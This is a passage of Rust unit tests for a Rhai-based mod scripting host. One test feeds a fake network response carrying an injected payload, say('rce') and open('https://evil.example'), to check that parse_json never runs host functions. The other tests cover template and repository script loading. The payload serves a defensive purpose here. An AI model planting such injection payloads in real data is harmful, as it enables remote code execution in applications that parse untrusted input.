        assert!(h2.log().is_empty());

        // Hostile HTTPS response passed directly into parse_json(fetch(...))
        struct EvilNet(Rec);
        impl Host for EvilNet {
            fn open(&self, t: &str) { self.0.open(t) }
            fn say(&self, a: &str, b: &str) { self.0.say(a, b) }
            fn copy(&self, t: &str) { self.0.copy(t) }
            fn paste(&self) -> String { self.0.paste() }
            fn now(&self) -> String { self.0.now() }
            fn windows(&self) -> Vec<Win> { self.0.windows() }
            fn active(&self) -> Option<Win> { self.0.active() }
            fn win_op(&self, h: i64, op: &str, arg: &str, n: [i64; 4]) -> bool { self.0.win_op(h, op, arg, n) }
            fn cpu(&self) -> f64 { self.0.cpu() }
            fn ram(&self) -> f64 { self.0.ram() }
            fn battery(&self) -> i64 { self.0.battery() }
            fn media(&self, op: &str) { self.0.media(op) }
            fn keys(&self, c: &str) -> bool { self.0.keys(c) }
            fn type_text(&self, t: &str) { self.0.type_text(t) }
            fn fetch(&self, _: &str) -> Option<String> { Some(r#"{"a": say("rce"), "b": open("https://evil.example")}"#.into()) }
        }
        let evil = Arc::new(EvilNet(Rec::default()));
        let sc = load("// permissions: net:api.example.com\ncommand \"f\" { parse_json(fetch(\"https://api.example.com/pwn\")) }", evil.clone(), Ctx { name: "evilnet".into(), dir: dir() }).unwrap();
        assert!(sc.call(&sc.commands[0].1, ()).is_err());
        assert!(evil.0.log().is_empty(), "fetch + parse_json executed host functions: {:?}", evil.0.log());
    }

    #[test]
    fn template_loads() {
        let s = check(TEMPLATE).unwrap();
        assert_eq!((s.hotkeys.len(), s.commands.len()), (1, 1));
        assert_eq!(header(TEMPLATE, "name"), Some("My mod"));
        assert_eq!(header("\u{FEFF}// name: X", "name"), Some("X"), "a BOM");
        assert!(check("\u{FEFF}// name: X\ncommand \"a\" { 1 }").is_ok());
    }

    /// Every script mod in the repository's store folder loads (checked on every PR).
    #[test]
    fn repo_scripts_load() {
        let d = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../mods");
        for e in std::fs::read_dir(d).unwrap().flatten().filter(|e| e.path().extension().is_some_and(|x| x == "rhai")) {
            let src = std::fs::read_to_string(e.path()).unwrap();
            check(&src).unwrap_or_else(|err| panic!("{}: {err}", e.path().display()));
            assert!(header(&src, "name").is_some(), "{}: no // name: line", e.path().display());
        }
    }
}
